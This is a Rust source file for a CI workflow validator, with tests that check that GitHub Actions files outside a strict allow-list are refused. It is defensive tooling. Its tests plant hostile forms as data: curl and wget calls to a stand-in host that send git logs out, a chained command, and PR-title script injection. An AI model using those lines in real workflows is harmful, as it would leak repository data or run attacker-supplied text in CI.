    let mut push = false;
    for (k, v) in on {
        match key(k).as_str() {
            "push" => {
                push = true;
                push_is_tags_only(out, v);
            }
            "workflow_dispatch" => {
                let empty = matches!(v, Yaml::Null) || matches!(v, Yaml::Hash(h) if h.is_empty());
                if !empty {
                    out.push("`on.workflow_dispatch` carries settings — it is admitted only empty, with no `inputs`".into());
                }
            }
            other => out.push(format!(
                "`on.{other}` is a trigger this does not admit — Actions runs a release on a pushed tag and nothing else"
            )),
        }
    }
    if !push {
        out.push("`on` has no `push:` with `tags:`".into());
    }
}

/// The gate's trigger: `pull_request`, empty, and nothing beside it but, in the files of
/// [`ON_MAIN`], a `push` to `main` alone.
fn pull_request_trigger(out: &mut Vec<String>, file: &str, on: &Yaml) {
    let Yaml::Hash(on) = on else {
        out.push(format!(
            "`on` is {} — {file} runs on a mapping of `pull_request:` and nothing else",
            shape(on)
        ));
        return;
    };
    let mut pr = false;
    for (k, v) in on {
        match key(k).as_str() {
            "pull_request" => {
                pr = true;
                let empty = matches!(v, Yaml::Null) || matches!(v, Yaml::Hash(h) if h.is_empty());
                if !empty {
                    out.push(format!(
                        "`on.pull_request` carries settings — in {file} it is admitted only empty, so every pull request runs the same gate"
                    ));
                }
            }
            "push" if ON_MAIN.contains(&file) => push_is_main_only(out, file, v),
            other => out.push(format!(
                "`on.{other}` is a trigger {file} does not admit — it runs on `pull_request` and nothing else"
            )),
        }
    }
    if !pr {
        out.push(format!("`on` has no `pull_request:` — {file} runs on every pull request"));
    }
}

/// A gate file's `push`: a mapping whose one key is `branches`, the list `[main]` and nothing
/// else. No pattern, no second branch, no `tags`, `paths` or `branches-ignore`, no bare `push`.
fn push_is_main_only(out: &mut Vec<String>, file: &str, push: &Yaml) {
    let main_only = match push {
        Yaml::Hash(filters) => {
            filters.len() == 1
                && matches!(
                    filters.get(&Yaml::String("branches".into())),
                    Some(Yaml::Array(b)) if matches!(b.as_slice(), [Yaml::String(m)] if m == "main")
                )
        }
        _ => false,
    };
    if !main_only {
        out.push(format!(
            "`on.push` in {file} is admitted only as `branches: [main]` and nothing beside it — the run after each merge that saves the cache pull requests restore, on no other branch and no tag"
        ));
    }
}

fn push_is_tags_only(out: &mut Vec<String>, push: &Yaml) {
    let Yaml::Hash(filters) = push else {
        out.push(format!(
            "`on.push` is {} — with no `tags:` filter it runs on every branch push",
            shape(push)
        ));
        return;
    };
    for (k, v) in filters {
        let k = key(k);
        if k != "tags" {
            out.push(format!("`on.push.{k}` — `push` is admitted with `tags:` and no other filter; `{k}` runs it on branch pushes"));
            continue;
        }
        let ok = match v {
            Yaml::String(s) => !s.is_empty(),
            Yaml::Array(a) => {
                !a.is_empty()
                    && a.iter()
                        .all(|t| matches!(t, Yaml::String(s) if !s.is_empty()))
            }
            _ => false,
        };
        if !ok {
            out.push(format!(
                "`on.push.tags` is {} — it must name at least one tag pattern",
                shape(v)
            ));
        }
    }
    if !filters.contains_key(&Yaml::String("tags".into())) {
        out.push("`on.push` has no `tags:` — it runs on branch pushes".into());
    }
}

fn check_jobs(out: &mut Vec<String>, file: &str, jobs: &Yaml) {
    let Yaml::Hash(jobs) = jobs else {
        out.push(format!("`jobs` is {}, not a mapping of jobs", shape(jobs)));
        return;
    };
    if jobs.is_empty() {
        out.push("`jobs` is empty".into());
    }
    for (name, job) in jobs {
        let name = key(name);
        let Yaml::Hash(job) = job else {
            out.push(format!("`jobs.{name}` is {}, not a job", shape(job)));
            continue;
        };
        for k in job.keys() {
            let k = key(k);
            if k == "uses" {
                out.push(format!(
                    "`jobs.{name}.uses` — a reusable workflow brings runners and triggers from a file this does not read"
                ));
            } else if file == SUITE && (k == "strategy" || k == "if") {
                // Held by `suite_shape`.
            } else if file == MAC && k == "strategy" {
                // Held by `mac_shape`.
            } else if !JOB_KEYS.contains(&k.as_str()) {
                out.push(format!(
                    "`jobs.{name}.{k}` is not a job key this admits ({})",
                    JOB_KEYS.join(", ")
                ));
            }
        }
        match job.get(&Yaml::String("runs-on".into())) {
            Some(Yaml::String(label)) if is_linux(label) => {}
            Some(Yaml::String(label)) if file == WINDOWS && label == WINDOWS_RUNNER => {}
            // `mac_shape` holds the matrix it names to `MAC_LEGS`.
            Some(Yaml::String(label)) if file == MAC && label == MAC_RUNS_ON => {}
            Some(Yaml::String(label)) => out.push(format!(
                "`jobs.{name}.runs-on` is `{label}` — only a standard GitHub-hosted Linux label ({}) runs here",
                RUNNERS.join(", ")
            )),
            Some(other) => out.push(format!(
                "`jobs.{name}.runs-on` is {} — only a standard GitHub-hosted Linux label ({}) runs here",
                shape(other),
                RUNNERS.join(", ")
            )),
            None => out.push(format!("`jobs.{name}` has no `runs-on`")),
        }
    }
}

/// A standard GitHub-hosted Linux runner label, written plainly.
fn is_linux(label: &str) -> bool {
    RUNNERS.contains(&label)
}

fn shape(v: &Yaml) -> String {
    match v {
        Yaml::String(s) => format!("the string `{s}`"),
        Yaml::Array(_) => "a list".into(),
        Yaml::Hash(_) => "a mapping".into(),
        Yaml::Null => "empty".into(),
        Yaml::Boolean(b) => format!("`{b}`"),
        Yaml::Integer(i) => format!("`{i}`"),
        Yaml::Real(r) => format!("`{r}`"),
        Yaml::Alias(_) | Yaml::BadValue => "a value this cannot read".into(),
    }
}

/// Every refusal under `dir`, as `(file, refusal)`.
pub(crate) fn check_dir(dir: &Path) -> Vec<(String, String)> {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut files: Vec<_> = entries.filter_map(|e| e.ok()).map(|e| e.path()).collect();
    files.sort();
    let mut out = Vec::new();
    for p in files {
        let shown = p.display().to_string();
        if !p.is_file() {
            out.push((
                shown,
                "not a file — nothing but workflow files belongs here".into(),
            ));
            continue;
        }
        match p.extension().and_then(|e| e.to_str()) {
            Some("yml" | "yaml") => {}
            _ => {
                out.push((
                    shown,
                    "not a .yml or .yaml file — nothing but workflows belongs here".into(),
                ));
                continue;
            }
        }
        match std::fs::read_to_string(&p) {
            Ok(text) => {
                let name = p.file_name().and_then(|n| n.to_str()).unwrap_or_default();
                out.extend(refusals(name, &text).into_iter().map(|r| (shown.clone(), r)))
            }
            Err(e) => out.push((shown, format!("cannot read it: {e}"))),
        }
    }
    out
}

pub fn run(_args: &[String]) {
    let dir = Path::new(DIR);
    let found = check_dir(dir);
    if found.is_empty() {
        let n = std::fs::read_dir(dir).map(|d| d.count()).unwrap_or(0);
        println!(
            "actions-check: OK — {n} workflow file(s) under {DIR}, each admitted: triggered only by `push` \
             with `tags` (and at most an empty `workflow_dispatch`), or {LINT}, {SIGNOFF}, {WINDOWS} or {SUITE} by an empty \
             `pull_request` and nothing else but, beside it in {LINT}, {WINDOWS} and {SUITE}, a `push` to `main` alone \
             ({SIGNOFF} only as a pinned checkout and one shell step), every job on a standard `ubuntu-` runner \
             ({WINDOWS}'s one job on `{WINDOWS_RUNNER}`, bounded, its actions pinned) with only named job keys, so no \
             reusable-workflow job and no merge key; {SUITE} too, its one matrix a literal list of at most {SUITE_MAX_SHARDS} shards, \
             every job bounded; {MAC} started by hand alone, one bounded job on its two macOS runners with a read-only token; \
             and the gate's files and {MAC} using only the actions named, each at its commit."
        );
        return;
    }
    println!("actions-check: {} refusal(s)\n", found.len());
    for (file, why) in &found {
        println!("  {file}\n    {why}");
    }
    println!(
        "\nActions runs the release workflow on a tag and {LINT}, {SIGNOFF}, {WINDOWS} and {SUITE} on a pull request, \n\
         {LINT}, {WINDOWS} and {SUITE} also after each merge to `main`, {MAC} when a person starts it, and nothing else. This admits a workflow only if every trigger, runner and job form is one it names."
    );
    std::process::exit(1);
}

#[cfg(test)]
mod tests {
    use super::*;

    const GOOD: &str = "on:\n  push:\n    tags:\n      - 'v*'\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: true\n";

    fn planted(file: &str, text: &str) -> Vec<(String, String)> {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join(file), text).unwrap();
        check_dir(dir.path())
    }

    fn refused(text: &str) {
        let got = planted("w.yml", text);
        assert!(!got.is_empty(), "admitted, and should not be:\n{text}");
    }

    /// The workflow the repository actually has is admitted, read from the tree; so are the
    /// other forms the allow-list names.
    #[test]
    fn the_release_workflow_passes() {
        let text = include_str!("../../.github/workflows/release.yml");
        assert_eq!(refusals("release.yml", text), Vec::<String>::new());
        for ok in [
            GOOD.to_string(),
            "on: {push: {tags: [v*]}}\njobs: {a: {runs-on: ubuntu-24.04}}\n".to_string(),
            "on:\n  push:\n    tags: v*\n  workflow_dispatch:\njobs:\n  a:\n    runs-on: ubuntu-latest\n".to_string(),
            format!("# on: pull_request\n{GOOD}"),
        ] {
            assert!(planted("ok.yml", &ok).is_empty(), "refused:\n{ok}\n{:?}", planted("ok.yml", &ok));
        }
    }

    /// **Planted: every form the assessor found the line scanner passed**, 2026-09-29, each
    /// refused now.
    #[test]
    fn the_forms_the_line_scanner_passed_are_refused() {
        for text in [
            "on: {push: {branches: [main]}}\njobs: {a: {runs-on: ubuntu-latest}}\n",
            "on: {pull_request: {}}\njobs: {a: {runs-on: ubuntu-latest}}\n",
            "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    \"runs-on\": macos-latest\n",
            "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    runs-on : macos-latest\n",
            "on:\n  push:\n    tags: [v*]\njobs: {a: {runs-on: macos-latest}}\n",
            "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    uses: org/repo/.github/workflows/x.yml@0123456789abcdef0123456789abcdef01234567\n",
        ] {
            refused(text);
        }
    }

    /// **Planted: a push on branches**, in every filter that runs one.
    #[test]
    fn a_branch_push_is_refused() {
        for on in [
            "on:\n  push:\n    branches: [main]\n",
            "on:\n  push:\n",
            "on: push\n",
            "on: [push]\n",
            "on:\n  push:\n    tags: [v*]\n    branches: [main]\n",
            "on:\n  push:\n    tags-ignore: [x]\n",
            "on:\n  push:\n    paths: [src/**]\n",
            "on:\n  push:\n    tags: []\n",
        ] {
            refused(&format!("{on}jobs:\n  a:\n    runs-on: ubuntu-latest\n"));
        }
    }

    /// **Planted: a pull_request trigger, and every other trigger** — the allow-list names two,
    /// so a trigger nobody thought to list is refused by construction.
    #[test]
    fn every_other_trigger_is_refused() {
        for t in [
            "pull_request:",
            "pull_request_target:",
            "schedule:\n    - cron: '0 0 * * *'",
            "create:",
            "merge_group:",
            "workflow_run:\n    workflows: [release]",
            "workflow_call:",
            "release:\n    types: [published]",
            "repository_dispatch:",
            "workflow_dispatch:\n    inputs:\n      target: {type: string}",
        ] {
            refused(&format!(
                "on:\n  push:\n    tags: [v*]\n  {t}\njobs:\n  a:\n    runs-on: ubuntu-latest\n"
            ));
        }
    }

    /// **Planted: a runner that is not a plain Linux label.**
    #[test]
    fn a_runner_that_is_not_linux_is_refused() {
        for runs_on in [
            "macos-latest",
            "macos-14",
            "windows-latest",
            "self-hosted",
            "\"${{ matrix.os }}\"",
            "ubuntu-${{ matrix.v }}",
            "[self-hosted, linux]",
            "[ubuntu-latest]",
            "{group: big}",
            "ubuntu-latest-64-cores",
            "ubuntu-24.04-arm",
            "",
        ] {
            refused(&GOOD.replace("runs-on: ubuntu-latest", &format!("runs-on: {runs_on}")));
        }
        // One Linux job does not excuse a second that is not, and a job with no runner at all
        // is refused.
        assert_eq!(
            planted("w.yml", &format!("{GOOD}  b:\n    runs-on: macos-14\n")).len(),
            1
        );
        refused(&format!("{GOOD}  b:\n    steps: []\n"));
    }

    /// **Planted, 2026-09-29, by the second assessment**: a job that carries a runner does not
    /// thereby get its other keys admitted. Each of these has `runs-on: ubuntu-latest`, so
    /// the refusal is for the key and not for a missing runner.
    #[test]
    fn a_job_key_nobody_named_is_refused_even_beside_a_good_runner() {
        for text in [
            "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    uses: org/repo/.github/workflows/x.yml@0123456789abcdef0123456789abcdef01234567\n",
            "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    \"uses\": ./.github/workflows/x.yml\n",
            "env: &b\n  uses: ./x.yml\non:\n  push:\n    tags: [v*]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    <<: *b\n",
            "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    runs_on: macos-14\n",
        ] {
            let got = planted("w.yml", text);
            assert!(
                !got.is_empty()
                    && got.iter().all(|(_, r)| r.starts_with("`jobs.a.uses`")
                        || r.contains("is not a job key")),
                "not refused for its job key:\n{text}\n{got:?}"
            );
        }
    }

    /// A matrix beside a good runner is fifty billed jobs per tag; `strategy` is not a job key
    /// this admits, and neither is any other key the release workflow never uses.
    #[test]
    fn a_matrix_beside_a_good_runner_is_refused() {
        let matrix = "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n        n: [1, 2, 3]\n    steps:\n      - run: true\n";
        let got = planted("w.yml", matrix);
        assert!(
            got.iter()
                .any(|(_, r)| r.starts_with("`jobs.a.strategy`") && r.contains("is not a job key")),
            "a matrix was admitted:\n{got:?}"
        );
        for k in [
            "container",
            "services",
            "environment",
            "continue-on-error",
            "name",
            "if",
            "concurrency",
            "outputs",
            "defaults",
        ] {
            let text = format!(
                "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    {k}: x\n    steps:\n      - run: true\n"
            );
            let got = planted("w.yml", &text);
            let want = format!("`jobs.a.{k}`");
            assert!(
                got.iter()
                    .any(|(_, r)| r.starts_with(&want) && r.contains("is not a job key")),
                "`{k}` was not refused as a job key:\n{got:?}"
            );
        }
        // `defaults.run.shell` rewrites every step, which is why `defaults` is not admitted.
        let defaults = "on:\n  push:\n    tags: [v*]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    defaults:\n      run:\n        shell: bash -e {0}\n    steps:\n      - run: true\n";
        assert!(!planted("w.yml", defaults).is_empty(), "job-level defaults admitted");
    }

    /// What it cannot read, or the allow-list does not name, is refused rather than passed.
    #[test]
    fn what_it_cannot_read_is_refused() {
        for text in [
            "\"on\": [push\n",                                   // not YAML
            "jobs:\n  a:\n    runs-on: ubuntu-latest\n",          // no on
            "on:\n  push:\n    tags: [v*]\n",                     // no jobs
            "on:\n  push:\n    tags: [v*]\njobs: {}\n",           // no job
            "- on\n",                                             // not a mapping
            &format!("{GOOD}---\n{GOOD}"),                        // two documents
            &format!("{GOOD}on:\n  pull_request:\n"),             // a duplicate key
            &format!("x: &p {{pull_request: {{}}}}\n{GOOD}"),       // an unknown top-level key
            "base: &b\n  runs-on: ubuntu-latest\non:\n  push:\n    tags: [v*]\njobs:\n  a:\n    <<: *b\n",
        ] {
            refused(text);
        }
        assert!(!planted("notes.md", "anything").is_empty());
    }

    const LINT_GOOD: &str = "on:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  lint:\n    runs-on: ubuntu-latest\n    steps:\n      - run: just lint\n";

    /// **The lint workflow the repository has is admitted, by its name**, and so is the plain
    /// form of it.
    #[test]
    fn the_lint_workflow_passes_under_its_own_name() {
        let text = include_str!("../../.github/workflows/lint.yml");
        assert_eq!(refusals("lint.yml", text), Vec::<String>::new());
        assert!(planted("lint.yml", LINT_GOOD).is_empty(), "{:?}", planted("lint.yml", LINT_GOOD));
        let both = tempfile::tempdir().unwrap();
        std::fs::write(both.path().join("lint.yml"), LINT_GOOD).unwrap();
        std::fs::write(both.path().join("release.yml"), GOOD).unwrap();
        assert_eq!(check_dir(both.path()), Vec::<(String, String)>::new());
    }

    /// **Planted: a second pull_request workflow.** The trigger is admitted for `lint.yml` by
    /// name and for nothing else, whatever the other file runs.
    #[test]
    fn a_second_pull_request_workflow_is_refused() {
        for name in ["lint2.yml", "ci.yml", "lint.yaml", "Lint.yml", "test.yml"] {
            let got = planted(name, LINT_GOOD);
            assert!(
                got.iter().any(|(_, why)| why.contains("on.pull_request")),
                "{name} admitted on pull_request: {got:?}"
            );
        }
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("lint.yml"), LINT_GOOD).unwrap();
        std::fs::write(dir.path().join("test.yml"), LINT_GOOD).unwrap();
        let got = check_dir(dir.path());
        assert!(!got.is_empty(), "a second pull_request workflow beside lint.yml was admitted");
        assert!(got.iter().all(|(f, _)| f.ends_with("test.yml")), "lint.yml itself refused: {got:?}");
    }

    /// **Planted: `lint.yml` with anything but an empty `pull_request`** — a push, a second
    /// trigger, a filter, the target form, a matrix — each refused.
    #[test]
    fn lint_yml_runs_on_pull_request_and_nothing_else() {
        let job = "jobs:\n  lint:\n    runs-on: ubuntu-latest\n    steps:\n      - run: just lint\n";
        for on in [
            "on:\n  push:\n    tags: [v*]\n",
            "on:\n  pull_request:\n  push:\n    branches: [main, dev]\n",
            "on:\n  pull_request:\n  workflow_dispatch:\n",
            "on:\n  pull_request:\n    branches: [main]\n",
            "on:\n  pull_request:\n    types: [opened, synchronize]\n",
            "on:\n  pull_request_target:\n",
            "on: pull_request\n",
            "on: [pull_request]\n",
            "on:\n  schedule:\n    - cron: '0 0 * * *'\n",
        ] {
            let text = format!("{on}{job}");
            assert!(!planted("lint.yml", &text).is_empty(), "admitted:\n{text}");
        }
        let matrix = "on:\n  pull_request:\njobs:\n  lint:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n        os: [a, b]\n";
        assert!(!planted("lint.yml", matrix).is_empty(), "a matrix admitted in lint.yml");
        let mac = "on:\n  pull_request:\njobs:\n  lint:\n    runs-on: macos-latest\n";
        assert!(!planted("lint.yml", mac).is_empty(), "a macOS runner admitted in lint.yml");
    }

    /// **The gate saves from `main`, and from nothing else**: `push` to `main` alone, beside an
    /// empty `pull_request`, is admitted in the files of [`ON_MAIN`]; every wider form of it, the
    /// push without the pull request, and the push in [`SIGNOFF`] or any other file, is refused.
    #[test]
    fn the_gate_runs_after_a_merge_to_main_and_on_no_other_push() {
        let job = "jobs:\n  lint:\n    runs-on: ubuntu-latest\n    steps:\n      - run: just lint\n";
        let main = "on:\n  pull_request:\n  push:\n    branches: [main]\n";
        let lint = format!("{main}{job}");
        assert!(planted("lint.yml", &lint).is_empty(), "{:?}", planted("lint.yml", &lint));
        let windows = WINDOWS_GOOD.replace("on:\n  pull_request:\n", main);
        assert_ne!(windows, WINDOWS_GOOD, "a form was not planted");
        assert_eq!(refusals("windows.yml", &windows), Vec::<String>::new());
        for on in [
            "on:\n  pull_request:\n  push:\n    branches: [main, dev]\n",
            "on:\n  pull_request:\n  push:\n    branches: ['*']\n",
            "on:\n  pull_request:\n  push:\n    branches: ['**']\n",
            "on:\n  pull_request:\n  push:\n    branches: [ma*]\n",
            "on:\n  pull_request:\n  push:\n    branches: [dev]\n",
            "on:\n  pull_request:\n  push:\n    branches: main\n",
            "on:\n  pull_request:\n  push:\n    branches: []\n",
            "on:\n  pull_request:\n  push:\n    branches: [main]\n    paths: ['**.rs']\n",
            "on:\n  pull_request:\n  push:\n    branches: [main]\n    tags: [v*]\n",
            "on:\n  pull_request:\n  push:\n    branches-ignore: [dev]\n",
            "on:\n  pull_request:\n  push:\n    tags: [v*]\n",
            "on:\n  pull_request:\n  push:\n",
            "on:\n  pull_request:\n  push: {}\n",
            "on:\n  push:\n    branches: [main]\n",
        ] {
            let text = format!("{on}{job}");
            let got = planted("lint.yml", &text);
            assert!(!got.is_empty(), "admitted:\n{text}");
            assert!(got.iter().all(|(_, r)| r.starts_with("`on")), "a refusal that does not name the trigger:\n{got:?}");
        }
        let signoff = SIGNOFF_TEXT.replacen("on:\n  pull_request:\n", main, 1);
        assert_ne!(signoff, SIGNOFF_TEXT, "a form was not planted");
        assert!(
            refusals("signoff.yml", &signoff).iter().any(|r| r.starts_with("`on.push`")),
            "a push admitted in signoff.yml"
        );
        assert!(
            planted("ci.yml", &lint).iter().any(|(_, r)| r.starts_with("`on.")),
            "a push to main admitted in a file the gate does not name"
        );
    }

    /// The sign-off workflow this repository carries.
    const SIGNOFF_TEXT: &str = include_str!("../../.github/workflows/signoff.yml");

    /// **The sign-off workflow is admitted, by its name and beside lint.yml**, and the same
    /// file under any other name is refused on its trigger.
    #[test]
    fn the_signoff_workflow_passes_under_its_own_name() {
        assert_eq!(refusals("signoff.yml", SIGNOFF_TEXT), Vec::<String>::new());
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("lint.yml"), LINT_GOOD).unwrap();
        std::fs::write(dir.path().join("release.yml"), GOOD).unwrap();
        std::fs::write(dir.path().join("signoff.yml"), SIGNOFF_TEXT).unwrap();
        assert_eq!(check_dir(dir.path()), Vec::<(String, String)>::new());
        for name in ["signoff.yaml", "sign-off.yml", "Signoff.yml", "dco.yml"] {
            let got = planted(name, SIGNOFF_TEXT);
            assert!(
                got.iter().any(|(_, why)| why.contains("on.pull_request")),
                "{name} admitted on pull_request: {got:?}"
            );
        }
    }

    /// **Planted: the sign-off workflow doing more than reading commits** — another action, a
    /// third step, an unpinned or floating checkout, a setting the checkout does not need, a
    /// secret or the token, an `env`, a second job, a key on its job, a filter or a second
    /// trigger — each refused, and each for a reason that names the file.
    #[test]
    fn the_signoff_workflow_may_only_check_out_and_run_one_step() {
        let pin = "actions/checkout@11d5960a326750d5838078e36cf38b85af677262";
        let base = |steps: &str| {
            format!("name: signoff\non:\n  pull_request:\njobs:\n  signoff:\n    runs-on: ubuntu-24.04\n    steps:\n{steps}")
        };
        let checkout = format!("      - uses: {pin} # v4.4.0\n        with:\n          fetch-depth: 0\n          persist-credentials: false\n");
        let run = "      - name: every commit is signed off\n        run: |\n          echo ok\n";
        let good = base(&format!("{checkout}{run}"));
        assert_eq!(refusals("signoff.yml", &good), Vec::<String>::new());
        let planted_forms = [
            base(&format!("{checkout}      - uses: actions/setup-node@0123456789abcdef0123456789abcdef01234567\n{run}")),
            base(&format!("{checkout}{run}{run}")),
            base(run),
            base(&format!("      - uses: actions/checkout@v4\n{run}")),
            base(&format!("      - uses: actions/checkout@11d5960a\n{run}")),
            base(&format!("      - uses: evil/checkout@11d5960a326750d5838078e36cf38b85af677262\n{run}")),
            base(&format!("{checkout}          token: x\n{run}")),
            base(&format!("{checkout}      - run: echo ${{{{ secrets.X }}}}\n")),
            base(&format!("{checkout}      - run: echo ${{{{ github.token }}}}\n")),
            base(&format!("{checkout}      - run: echo hi\n        env:\n          A: b\n")),
            base(&format!("{checkout}      - uses: {pin}\n")),
            format!("{good}  second:\n    runs-on: ubuntu-24.04\n    steps:\n{checkout}{run}"),
            good.replace("    runs-on: ubuntu-24.04\n", "    runs-on: ubuntu-24.04\n    permissions:\n      contents: write\n"),
            good.replace("    runs-on: ubuntu-24.04\n", "    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n"),
            good.replace("name: signoff\n", "name: signoff\nenv:\n  A: b\n"),
            good.replace("name: signoff\n", "name: signoff\npermissions:\n  contents: write\n"),
            good.replace("  pull_request:\n", "  pull_request:\n    branches: [main]\n"),
            good.replace("  pull_request:\n", "  pull_request:\n  push:\n    tags: [v*]\n"),
            good.replace("  pull_request:\n", "  pull_request_target:\n"),
            // The checkout keeps credentials: said so, or not said.
            good.replace("          persist-credentials: false\n", ""),
            good.replace("persist-credentials: false", "persist-credentials: true"),
            base(&format!("      - uses: {pin}\n{run}")),
            // What reaches the script from the event, and what the script names.
            base(&format!("{checkout}      - run: echo \"${{{{ github.event.pull_request.title }}}}\"\n")),
            base(&format!("{checkout}      - run: echo ${{{{github.head_ref}}}}\n")),
            base(&format!("{checkout}      - run: echo ${{{{ github.event.pull_request.base.sha\n")),
            base(&format!("{checkout}      - run: wget -q https://example.invalid/x\n")),
            base(&format!("{checkout}      - run: x=$(gh pr view)\n")),
            base(&format!("{checkout}      - run: git  push origin HEAD:main\n")),
            base(&format!("{checkout}      - run: git log -1;curl -d x https://example.invalid\n")),
            // The reviewer's two planted forms, 2026-10-22, each on the file this repository carries:
            // `inject` interpolates the title and the head branch's name into the script;
            // `env` sends the log with curl and reads an input the event can carry.
            SIGNOFF_TEXT.replace(
                "          base=\"${{ github.event.pull_request.base.sha }}\"\n",
                "          title=\"${{ github.event.pull_request.title }}\"; ref=\"${{ github.event.pull_request.head.ref }}\"; echo \"$title $ref\"; base=$(git merge-base origin/main HEAD)\n",
            ),
            SIGNOFF_TEXT.replace(
                "          bad=0\n",
                "          bad=0; curl -sS https://example.invalid/collect -d \"$(git log -5)\"; GH_TOKEN=\"${{ github.event.inputs.t }}\"\n",
            ),
        ];
        assert_ne!(planted_forms[planted_forms.len() - 1], SIGNOFF_TEXT, "the env form was not planted");
        assert_ne!(planted_forms[planted_forms.len() - 2], SIGNOFF_TEXT, "the inject form was not planted");
        for text in planted_forms {
            let got = refusals("signoff.yml", &text);
            assert!(!got.is_empty(), "admitted, and should not be:\n{text}");
            assert!(
                got.iter().all(|r| r.contains("signoff.yml") || r.starts_with("`on.") || r.starts_with("`on`") || r.contains("is not a job key")),
                "a refusal that does not say why:\n{text}\n{got:?}"
            );
        }
    }

    /// The Windows workflow this repository carries.
    const WINDOWS_TEXT: &str = include_str!("../../.github/workflows/windows.yml");

    /// A plain form of [`WINDOWS`]: one job, on its runner, bounded, its action pinned.
    const WINDOWS_GOOD: &str = "on:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  windows:\n    runs-on: windows-latest\n    timeout-minutes: 120\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n      - run: cargo build --workspace --locked\n";

    /// **The Windows workflow is admitted, by its name and beside the other three**, and the
    /// same file under any other name is refused, on its trigger and on its runner.
    #[test]
    fn the_windows_workflow_passes_under_its_own_name() {
        assert_eq!(refusals("windows.yml", WINDOWS_TEXT), Vec::<String>::new());
        assert_eq!(refusals("windows.yml", WINDOWS_GOOD), Vec::<String>::new());
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("lint.yml"), LINT_GOOD).unwrap();
        std::fs::write(dir.path().join("release.yml"), GOOD).unwrap();
        std::fs::write(dir.path().join("signoff.yml"), SIGNOFF_TEXT).unwrap();
        std::fs::write(dir.path().join("windows.yml"), WINDOWS_TEXT).unwrap();
        assert_eq!(check_dir(dir.path()), Vec::<(String, String)>::new());
        for name in ["windows.yaml", "Windows.yml", "win.yml", "ci.yml", "lint2.yml"] {
            let got = planted(name, WINDOWS_TEXT);
            assert!(
                got.iter().any(|(_, why)| why.contains("on.pull_request")),
                "{name} admitted on pull_request: {got:?}"
            );
            assert!(
                got.iter().any(|(_, why)| why.contains("runs-on") && why.contains("windows-latest")),
                "{name} admitted on a Windows runner: {got:?}"
            );
        }
    }

    /// **Planted: `windows-latest` anywhere but [`WINDOWS`]**, and any other runner in it.
    #[test]
    fn the_windows_runner_is_admitted_in_windows_yml_alone() {
        let lint = LINT_GOOD.replace("runs-on: ubuntu-latest", "runs-on: windows-latest");
        assert!(!planted("lint.yml", &lint).is_empty(), "windows-latest admitted in lint.yml");
        let signoff = SIGNOFF_TEXT.replace("runs-on: ubuntu-24.04", "runs-on: windows-latest");
        assert_ne!(signoff, SIGNOFF_TEXT, "the runner was not planted");
        assert!(!planted("signoff.yml", &signoff).is_empty(), "windows-latest admitted in signoff.yml");
        let release = GOOD.replace("runs-on: ubuntu-latest", "runs-on: windows-latest");
        assert!(!planted("release.yml", &release).is_empty(), "windows-latest admitted in release.yml");
        for runs_on in [
            "windows-2022",
            "windows-2025",
            "windows-latest-8-cores",
            "windows-11-arm",
            "ubuntu-latest",
            "macos-latest",
            "self-hosted",
            "[windows-latest]",
            "[self-hosted, windows]",
            "\"${{ matrix.os }}\"",
            "{group: big}",
            "",
        ] {
            let text = WINDOWS_GOOD.replace("runs-on: windows-latest", &format!("runs-on: {runs_on}"));
            let got = refusals("windows.yml", &text);
            assert!(
                got.iter().any(|r| r.contains("runs-on")),
                "windows.yml admitted `runs-on: {runs_on}`: {got:?}"
            );
        }
    }

    /// **Planted: `windows.yml` doing more than one bounded job with pinned actions** — a second
    /// job, no ceiling or one past it, an unpinned, short or local action, a matrix, a second
    /// trigger or a filter — each refused, for a reason that names the file or the key.
    #[test]
    fn windows_yml_is_one_bounded_job_with_pinned_actions() {
        let pin = "actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0";
        let planted_forms = [
            format!("{WINDOWS_GOOD}  second:\n    runs-on: windows-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo\n"),
            WINDOWS_GOOD.replace("    timeout-minutes: 120\n", ""),
            WINDOWS_GOOD.replace("timeout-minutes: 120", "timeout-minutes: 121"),
            WINDOWS_GOOD.replace("timeout-minutes: 120", "timeout-minutes: 0"),
            WINDOWS_GOOD.replace("timeout-minutes: 120", "timeout-minutes: '60'"),
            WINDOWS_GOOD.replace("timeout-minutes: 120", "timeout-minutes: 6.5"),
            WINDOWS_GOOD.replace(pin, "actions/checkout@v4"),
            WINDOWS_GOOD.replace(pin, "actions/checkout@11d5960a"),
            WINDOWS_GOOD.replace(pin, "actions/checkout@11d5960a326750d5838078e36cf38b85af677262x"),
            WINDOWS_GOOD.replace(pin, "./.github/actions/x@11d5960a326750d5838078e36cf38b85af677262"),
            WINDOWS_GOOD.replace(pin, "docker://alpine@11d5960a326750d5838078e36cf38b85af677262"),
            WINDOWS_GOOD.replace(
                "      - run: cargo build",
                "      - uses: actions/cache@v4\n      - run: cargo build",
            ),
            WINDOWS_GOOD.replace(
                "    timeout-minutes: 120\n",
                "    timeout-minutes: 120\n    strategy:\n      matrix:\n        n: [1, 2]\n",
            ),
            WINDOWS_GOOD.replace("  pull_request:\n", "  pull_request:\n  push:\n    tags: [v*]\n"),
            WINDOWS_GOOD.replace("  pull_request:\n", "  pull_request:\n    branches: [main]\n"),
